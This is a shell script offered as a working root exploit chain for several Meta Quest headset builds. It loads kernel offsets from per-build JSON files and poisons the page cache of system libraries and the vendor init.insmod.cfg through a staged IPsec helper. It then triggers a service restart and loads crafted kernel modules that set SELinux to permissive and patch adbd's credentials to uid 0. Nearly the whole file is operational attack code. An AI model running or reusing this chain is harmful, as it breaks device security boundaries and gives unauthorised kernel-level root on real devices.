#!/system/bin/sh
# TIRAMISU_FUGU_ALL_V2 - multi-target root chain for bundled Quest builds.
# Handles non-merged two-carrier targets (Quest 3) and merged single-carrier
# targets (Quest 3S / Quest 3SX / Quest 2 / Quest Pro). Every path lives under
# /data/local/tmp/.tiramisu.
#
# Usage:
#   sh fugu-root.sh                 auto-detect target from ro.build.version.incremental
#   sh fugu-root.sh <target_name>   force a specific bundled target

TMP=/data/local/tmp/.tiramisu
DF=$TMP/fugu
SETTLE=3

SPI=0xdeadbe10
KEYMAT=0x41

log()  { echo "[$(date +%H:%M:%S)] $*"; }
die()  { echo "FAIL: $*" >&2; exit 1; }

# ---- 2-level JSON value extractor (busybox-awk safe) ----
json_get() {
    awk -v top="$2" -v key="$3" '
        !in_top {
            if ($0 ~ ("\"" top "\"[[:space:]]*:[[:space:]]*\\{")) in_top = 1
            next
        }
        in_top {
            if ($0 ~ /^[[:space:]]*\}/) exit
            kp = "\"" key "\""
            p = index($0, kp)
            if (p == 0) next
            s = substr($0, p + length(kp))
            sub(/^[[:space:]]*:[[:space:]]*/, "", s)
            if (substr(s, 1, 1) == "\"") {
                sub(/^"/, "", s); sub(/".*/, "", s)
                print s; exit
            }
            sub(/[^0-9A-Za-z].*/, "", s)
            print s; exit
        }
    ' "$1"
}

# An interrupted run can leave its backgrounded q3.Stager alive as a PPID-1
# orphan holding the fixed IPsec SPI 0xdeadbe10.
reap_stale_stagers() {
    if command -v pgrep >/dev/null 2>&1; then
        reaped=0
        for pid in $(pgrep -f 'q3\.Stager' 2>/dev/null); do
            [ "$pid" = "$$" ] && continue
            log "reaping orphaned q3.Stager pid=$pid"
            kill -9 "$pid" 2>/dev/null && reaped=$((reaped+1))
        done
        [ "$reaped" -gt 0 ] && log "reaped $reaped orphaned stager(s)" || true
        return 0
    fi
    reaped=0
    for pdir in /proc/[0-9]*; do
        [ -r "$pdir/cmdline" ] || continue
        cmd=$(tr '\0' ' ' < "$pdir/cmdline" 2>/dev/null)
        case "$cmd" in
            *q3.Stager*)
                pid=$(basename "$pdir")
                [ "$pid" = "$$" ] && continue
                log "reaping orphaned q3.Stager pid=$pid"
                kill -9 "$pid" 2>/dev/null && reaped=$((reaped+1))
                ;;
        esac
    done
    [ "$reaped" -gt 0 ] && log "reaped $reaped orphaned stager(s)" || true
    return 0
}

# ---------- resolve target ----------
DEV_BUILD=$(getprop ro.build.version.incremental)
[ -n "$DEV_BUILD" ] || die "getprop ro.build.version.incremental returned empty"

if [ -n "${1:-}" ]; then
    TARGET="$1"
    FORCED_TARGET=1
    case "$TARGET" in
        *[!A-Za-z0-9_]*) die "bad target name: $TARGET" ;;
    esac
    log "target $TARGET (forced on cmdline, device build $DEV_BUILD)"
else
    FORCED_TARGET=0
    TARGET=""
    for json in "$DF"/targets/*.json; do
        [ -e "$json" ] || continue
        name=$(basename "$json" .json)
        if grep -q "\"build_incremental\"[[:space:]]*:[[:space:]]*\"$DEV_BUILD\"" "$json"; then
            TARGET="$name"
            break
        fi
    done
    [ -n "$TARGET" ] || die "no staged target JSON matches device build $DEV_BUILD"
    log "target $TARGET (auto-detected from device build $DEV_BUILD)"
fi

JSON="$DF/targets/$TARGET.json"
TG="$DF/targets/$TARGET"
[ -f "$JSON" ] || die "no $JSON"

TGT_BUILD=$(json_get "$JSON" device build_incremental)
if [ "$TGT_BUILD" != "$DEV_BUILD" ]; then
    if [ "$FORCED_TARGET" = "1" ]; then
        log "WARN: staged target $TARGET is build $TGT_BUILD, device is $DEV_BUILD (forced; continuing)"
    else
        die "staged target $TARGET is build $TGT_BUILD, device is $DEV_BUILD"
    fi
fi

# ---------- read JSON ----------
MERGED=$(json_get "$JSON" kernel merged)

DSEL=$(json_get "$JSON" kernel delta_selinux_from_anchor)
DFV=$(json_get "$JSON" kernel delta_findvpid_from_anchor)
DPT=$(json_get "$JSON" kernel delta_pidtask_from_anchor)
DSSUSE=$(json_get "$JSON" kernel delta_ssuse_from_anchor)
ENF_OFF=$(json_get "$JSON" kernel enforcing_off)
CRED_OFF=$(json_get "$JSON" kernel cred_off)
CRED_SEC_OFF=$(json_get "$JSON" kernel cred_security_off)

CARRIER_PATH=$(json_get "$JSON" carrier device_path)
CARRIER_LOCAL=$(json_get "$JSON" carrier local_ko)
ANCHOR_RELOC=$(json_get "$JSON" carrier anchor_reloc_off)

INJECT_KEY=inject_lib
INJECT_LIB=$(json_get "$JSON" inject_lib device_path)
if [ -z "$INJECT_LIB" ]; then
    INJECT_KEY=libeva
    INJECT_LIB=$(json_get "$JSON" libeva device_path)
fi
GAP_OFF=$(json_get "$JSON" "$INJECT_KEY" stub_gap_off)
GAP_SIZE=$(json_get "$JSON" "$INJECT_KEY" stub_gap_size)
CTOR_OFF=$(json_get "$JSON" "$INJECT_KEY" orig_ctor_off)
IA_OFF=$(json_get "$JSON" "$INJECT_KEY" init_array_off)

DUMP_OFF=$(json_get "$JSON" libandroid_servers dump_off)
DUMP_SIZE=$(json_get "$JSON" libandroid_servers dump_size)

CFG_OFF=$(json_get "$JSON" cfg inject_off)
CFG_LEN=$(json_get "$JSON" cfg inject_len)
[ -n "$CFG_OFF" ] || CFG_OFF=0x21
[ -n "$CFG_LEN" ] || CFG_LEN=54
SHELL_CFG_JSON=$(json_get "$JSON" cfg shell_poison_under_enforcing)
case "$SHELL_CFG_JSON" in
    true) SHELL_CFG=1 ;;
    *)    SHELL_CFG=0 ;;
esac

CARRIER_KO=$(basename "$CARRIER_LOCAL")
CARRIER_SRC="$DF/targets/$CARRIER_LOCAL"

CRED_CARRIER_LOCAL=$(json_get "$JSON" cred_carrier local_ko)
if [ -n "$CRED_CARRIER_LOCAL" ]; then
    CRED_CARRIER_SRC="$DF/targets/$CRED_CARRIER_LOCAL"
else
    CRED_CARRIER_SRC=""
fi

for v in DSEL DFV DPT DSSUSE ENF_OFF CRED_OFF CRED_SEC_OFF \
         CARRIER_PATH CARRIER_LOCAL INJECT_LIB \
         GAP_OFF GAP_SIZE CTOR_OFF IA_OFF DUMP_OFF DUMP_SIZE; do
    eval "val=\$$v"
    [ -n "$val" ] || die "missing $v from $JSON"
done

log "resolved: carrier=$CARRIER_PATH inject_lib=$INJECT_LIB shell_cfg=$SHELL_CFG merged=$MERGED"

# ---------- preflight ----------
ge_before=$(getenforce)
uid_before=$(id -u)
log "before: getenforce=$ge_before  uid=$uid_before"

[ -x "$DF/fugu" ]              || die "no $DF/fugu"
[ -f "$CARRIER_SRC" ]          || die "no $CARRIER_SRC"
[ -f "$TG/init.insmod.cfg" ]   || die "no init.insmod.cfg under $TG"
[ -f "$TMP/e2e.dex" ]          || die "no e2e.dex"
[ -x "$TMP/dfpoison" ]         || die "no $TMP/dfpoison"

ADBD_PID=$(pidof adbd)
[ -n "$ADBD_PID" ] || die "pidof adbd"
log "adbd pid = $ADBD_PID"

reap_stale_stagers

# ---------- stage SA ----------
rm -f "$TMP/stager.log" "$TMP/stager.err"
cd "$TMP" || die "cd $TMP"
CLASSPATH=e2e.dex app_process / q3.Stager 1800 > "$TMP/stager.log" 2> "$TMP/stager.err" &
STAGER_PID=$!
log "stager pid = $STAGER_PID"

cleanup() {
    if [ -n "${STAGER_PID:-}" ]; then
        kill "$STAGER_PID" 2>/dev/null
        STAGER_PID=""
    fi
    reap_stale_stagers
}
trap cleanup EXIT INT TERM

PORT=""
i=0
while [ "$i" -lt 40 ]; do
    sleep 1
    PORT=$(grep -oE 'ENCAPPORT=[0-9]+' "$TMP/stager.log" 2>/dev/null | head -1 | cut -d= -f2)
    [ -n "$PORT" ] && break
    kill -0 "$STAGER_PID" 2>/dev/null || break
    i=$((i + 1))
done
[ -n "$PORT" ] || { cat "$TMP/stager.log" "$TMP/stager.err" 2>/dev/null; die "no ENCAPPORT"; }
log "SA live on port $PORT"

# =====================================================================
# Non-merged two-carrier flow (Quest 3)
# =====================================================================
if [ "$MERGED" != "true" ]; then
    [ -n "$CRED_CARRIER_SRC" ] || die "non-merged target needs cred_carrier section in $JSON"
    [ -f "$CRED_CARRIER_SRC" ] || die "no $CRED_CARRIER_SRC"

    log "stage 1: simple-carrier (enforcing=0) on $CARRIER_KO"
    "$DF/fugu" simple-carrier "$CARRIER_SRC" "$TMP/flip.ko" \
        "$ANCHOR_RELOC" "$DSEL" || die "simple-carrier"

    log "stage 1: patch-cfg (2-file ctor)"
    "$DF/fugu" patch-cfg "$TG/init.insmod.cfg" "$CFG_OFF" "$CFG_LEN" \
        "$CARRIER_PATH" "$TMP/cfg_patched.bin" || die "patch-cfg"

    log "stage 1: inject.spec (2 files: flip.ko + cfg)"
    "$DF/fugu" inject-stub \
        "$SPI" "$KEYMAT" "$PORT" \
        "$CTOR_OFF" "$GAP_OFF" "$GAP_SIZE" "$IA_OFF" \
        "$TMP/out_inject.spec" \
        "$CARRIER_PATH" "$CARRIER_SRC" "$TMP/flip.ko" \
        /vendor/etc/init.insmod.cfg "$TG/init.insmod.cfg" "$TMP/cfg_patched.bin" || die "inject-stub"

    log "stage 1: libas.spec"
    "$DF/fugu" libas-stub \
        /dev/socket/property_service ctl.restart trackingservice \
        "$DUMP_OFF" "$DUMP_SIZE" "$TMP/out_libas.spec" || die "libas-stub"

    log "stage 1: poison inject-lib + libandroid (native dfpoison, Stager SA :$PORT)"
    out=$("$TMP/dfpoison" "$PORT" "$SPI" "$KEYMAT" \
        "$INJECT_LIB" "$TMP/out_inject.spec" \
        /system/lib64/libandroid_servers.so "$TMP/out_libas.spec" 2>&1)
    echo "$out"
    case "$out" in *"wrote="*) : ;; *) die "dfpoison batch (stage 1)" ;; esac

    log "stage 1: dumpsys input -> trackingservice restart"
    PID0=$(pidof trackingservice)
    dumpsys input >/dev/null 2>&1
    PID1=$PID0
    i=0
    while [ "$i" -lt 180 ]; do
        sleep 0.1
        PID1=$(pidof trackingservice)
        [ -n "$PID1" ] && [ "$PID1" != "$PID0" ] && break
        i=$((i + 1))
    done
    [ -z "$PID1" ]       && die "trackingservice died"
    [ "$PID1" = "$PID0" ] && die "trackingservice did not restart"
    log "trackingservice $PID0 -> $PID1"
    log "settling ${SETTLE}s for ctor to poison flip.ko + cfg"
    sleep "$SETTLE"

    log "stage 1: insmod_sh (flip SELinux)"
    setprop ctl.start insmod_sh

    ge_mid=$ge_before
    i=0
    while [ "$i" -lt 120 ]; do
        sleep 0.1
        ge_mid=$(getenforce)
        [ "$ge_mid" = "Permissive" ] && break
        i=$((i + 1))
    done
    [ "$ge_mid" = "Permissive" ] || die "stage 1 failed: getenforce=$ge_mid (expected Permissive)"
    log "stage 1 OK: SELinux $ge_before -> $ge_mid"

    log "stage 2: cred-carrier from $(basename "$CRED_CARRIER_LOCAL")"
    "$DF/fugu" cred-carrier "$CRED_CARRIER_SRC" "$TMP/uv.ko" \
        "$DSEL" "$DFV" "$DPT" "$ADBD_PID" "$DSSUSE" \
        "$ENF_OFF" "$CRED_OFF" "$CRED_SEC_OFF" || die "cred-carrier"

    log "stage 2: cfg.spec (insmod $TMP/uv.ko)"
    "$DF/fugu" cfg "$TG/init.insmod.cfg" "$CFG_OFF" "$CFG_LEN" \
        "$TMP/uv.ko" "$TMP/out_cfg_pe.spec" || die "cfg"

    log "stage 2: poison init.insmod.cfg (native dfpoison, Stager SA :$PORT)"
    cat /vendor/etc/init.insmod.cfg >/dev/null 2>&1
    out=$("$TMP/dfpoison" "$PORT" "$SPI" "$KEYMAT" \
        /vendor/etc/init.insmod.cfg "$TMP/out_cfg_pe.spec" 2>&1)
    echo "$out"
    case "$out" in *"wrote="*) : ;; *) die "dfpoison cfg (stage 2)" ;; esac

    log "stage 2: insmod_sh (load uv.ko, cred-patch adbd)"
    setprop ctl.start insmod_sh

    rooted=0
    ge_final=$ge_mid
    i=0
    while [ "$i" -lt 120 ]; do
        sleep 0.1
        ge_final=$(getenforce)
        adbd_uid=$(grep -m1 '^Uid:' /proc/"$ADBD_PID"/status 2>/dev/null | awk '{print $2}')
        if [ "$adbd_uid" = "0" ] && [ "$ge_final" = "Permissive" ]; then
            rooted=1; break
        fi
        i=$((i + 1))
    done

    echo ""
    echo "  target     : $TARGET"
    echo "  getenforce : $ge_before -> $ge_final"
    echo "  adbd uid   : $(grep -m1 '^Uid:' /proc/$ADBD_PID/status 2>/dev/null | awk '{print $2}')  (this shell: $(id -u))"
    echo ""
    if [ "$rooted" = "1" ]; then
        echo "OK: root adb ready. Open a NEW adb shell to get uid 0."
        exit 0
    fi
    echo "FAIL: chain did not complete."
    echo "  dmesg | grep -iE '$CARRIER_KO|usbip|module|avc'"
    exit 1
fi

# =====================================================================
# Merged single-carrier flow (Quest 3S / Quest 3SX / Quest 2 / Quest Pro)
# =====================================================================

log "build cred carrier"
"$DF/fugu" cred-carrier \
    "$CARRIER_SRC" "$TMP/rdbg_cred.ko" \
    "$DSEL" "$DFV" "$DPT" "$ADBD_PID" "$DSSUSE" \
    "$ENF_OFF" "$CRED_OFF" "$CRED_SEC_OFF" || die "cred-carrier"

STUB_LEN=""
if [ "$SHELL_CFG" = "1" ]; then
    log "build inject.spec (1 file: carrier)"
    stub_out=$("$DF/fugu" inject-stub \
        "$SPI" "$KEYMAT" "$PORT" \
        "$CTOR_OFF" "$GAP_OFF" "$GAP_SIZE" "$IA_OFF" \
        "$TMP/out_inject.spec" \
        "$CARRIER_PATH" "$CARRIER_SRC" "$TMP/rdbg_cred.ko" 2>&1) || die "inject-stub"
    echo "$stub_out"
else
    log "build patched cfg (for 2-file ctor)"
    "$DF/fugu" patch-cfg "$TG/init.insmod.cfg" "$CFG_OFF" "$CFG_LEN" \
        "$CARRIER_PATH" "$TMP/cfg_patched.bin" || die "patch-cfg"

    log "build inject.spec (2 files: carrier + cfg)"
    stub_out=$("$DF/fugu" inject-stub \
        "$SPI" "$KEYMAT" "$PORT" \
        "$CTOR_OFF" "$GAP_OFF" "$GAP_SIZE" "$IA_OFF" \
        "$TMP/out_inject.spec" \
        "$CARRIER_PATH" "$CARRIER_SRC" "$TMP/rdbg_cred.ko" \
        /vendor/etc/init.insmod.cfg "$TG/init.insmod.cfg" "$TMP/cfg_patched.bin" 2>&1) || die "inject-stub"
    echo "$stub_out"
fi
STUB_LEN=$(echo "$stub_out" | grep -oE 'stub=[0-9]+B' | head -1 | cut -d= -f2 | tr -d 'B')
[ -n "$STUB_LEN" ] || die "could not parse stub length from inject-stub output"
log "inject stub length = ${STUB_LEN}B"

log "build libas.spec"
"$DF/fugu" libas-stub \
    /dev/socket/property_service ctl.restart trackingservice \
    "$DUMP_OFF" "$DUMP_SIZE" "$TMP/out_libas.spec" || die "libas-stub"

log "poison inject-lib + libandroid (native dfpoison, Stager SA :$PORT)"
out=$("$TMP/dfpoison" "$PORT" "$SPI" "$KEYMAT" \
    "$INJECT_LIB" "$TMP/out_inject.spec" \
    /system/lib64/libandroid_servers.so "$TMP/out_libas.spec" 2>&1)
echo "$out"
case "$out" in *"wrote="*) : ;; *) die "dfpoison batch" ;; esac

log "dumpsys input -> trackingservice restart"
PID0=$(pidof trackingservice)
dumpsys input >/dev/null 2>&1
PID1=$PID0
i=0
while [ "$i" -lt 180 ]; do
    sleep 0.1
    PID1=$(pidof trackingservice)
    [ -n "$PID1" ] && [ "$PID1" != "$PID0" ] && break
    i=$((i + 1))
done
[ -z "$PID1" ]       && die "trackingservice died"
[ "$PID1" = "$PID0" ] && die "trackingservice did not restart"
log "trackingservice $PID0 -> $PID1"
log "settling ${SETTLE}s for ctor to poison $CARRIER_KO"
sleep "$SETTLE"

# Revert the inject-lib gap stub so a later process mapping inject-lib cannot
# re-fire the stub and XOR the carrier page cache a second time.
log "revert inject-lib stub before module load"
"$DF/fugu" inject-restore "$GAP_OFF" "$STUB_LEN" "$IA_OFF" "$CTOR_OFF" \
    "$TMP/out_inject_revert.spec" || die "inject-restore"

out=$("$TMP/dfpoison" "$PORT" "$SPI" "$KEYMAT" \
    "$INJECT_LIB" "$TMP/out_inject_revert.spec" 2>&1)
echo "$out"
case "$out" in *"wrote="*) : ;; *) die "dfpoison revert inject-lib" ;; esac

if [ "$SHELL_CFG" = "1" ]; then
    log "build cfg.spec (insmod $CARRIER_PATH)"
    "$DF/fugu" cfg "$TG/init.insmod.cfg" "$CFG_OFF" "$CFG_LEN" \
        "$CARRIER_PATH" "$TMP/out_cfg.spec" || die "cfg"

    log "poison init.insmod.cfg (native dfpoison, Stager SA :$PORT)"
    cat /vendor/etc/init.insmod.cfg >/dev/null 2>&1
    out=$("$TMP/dfpoison" "$PORT" "$SPI" "$KEYMAT" \
        /vendor/etc/init.insmod.cfg "$TMP/out_cfg.spec" 2>&1)
    echo "$out"
    case "$out" in *"wrote="*) : ;; *) die "dfpoison cfg" ;; esac
else
    log "cfg already poisoned by ctor (shell not readable under Enforcing)"
fi

log "setprop ctl.start insmod_sh"
setprop ctl.start insmod_sh

log "verify"
rooted=0
ge_after=$ge_before
i=0
while [ "$i" -lt 120 ]; do
    sleep 0.1
    ge_after=$(getenforce)
    adbd_uid=$(grep -m1 '^Uid:' /proc/"$ADBD_PID"/status 2>/dev/null | awk '{print $2}')
    if [ "$adbd_uid" = "0" ] && [ "$ge_after" = "Permissive" ]; then
        rooted=1; break
    fi
    i=$((i + 1))
done

echo ""
echo "  target     : $TARGET"
echo "  getenforce : $ge_before -> $ge_after"
echo "  adbd uid   : $(grep -m1 '^Uid:' /proc/$ADBD_PID/status 2>/dev/null | awk '{print $2}')  (this shell: $(id -u))"
echo ""
if [ "$rooted" = "1" ]; then
    echo "OK: root adb ready. Open a NEW adb shell to get uid 0."
    exit 0
fi
echo "FAIL: chain did not complete."
echo "  dmesg | grep -iE '$CARRIER_KO|module|avc'"
exit 1
